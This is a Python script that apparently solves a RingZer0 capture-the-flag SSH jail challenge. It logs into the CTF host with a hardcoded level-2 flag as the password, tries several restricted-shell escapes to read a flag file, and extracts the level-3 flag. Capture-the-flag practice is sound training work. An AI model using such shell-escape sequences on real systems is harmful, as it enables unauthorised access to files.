#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def send(chan, line, seconds=1.0):
    chan.send(line + "\n")
    return read_some(chan, seconds)


def connect(level, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port={3: 10220, 4: 10221, 5: 10222}[level],
        username=f"level{level}",
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="xterm", width=180, height=60)
    return client, chan


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    level2_flag = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
    client, chan = connect(3, level2_flag)
    transcript = [f"NONCE={nonce}\n", read_some(chan, 2.0)]
    payloads = [
        "vi /home/level3/flag.txt",
        "\x1b:q!\n",
        "vim /home/level3/flag.txt",
        "\x1b:q!\n",
        "more /home/level3/flag.txt",
        "tail /home/level3/flag.txt",
        "awk 1 /home/level3/flag.txt",
        "perl -ne 'print' /home/level3/flag.txt",
    ]
    for payload in payloads:
        transcript.append(f"\n$ {payload!r}\n")
        if payload.endswith("\n"):
            chan.send(payload)
            out = read_some(chan, 1.5)
        else:
            out = send(chan, payload, 2.0)
        transcript.append(out)
        if "FLAG-" in out:
            break
    chan.close()
    client.close()
    text = "".join(transcript)
    sys.stdout.write(text)
    flags = FLAG_RE.findall(text)
    if flags:
        print(f"LEVEL3_FLAG={flags[-1]}")
        print(f"NONCE_ECHO={nonce}")
        return 0
    print("NO_FLAG")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
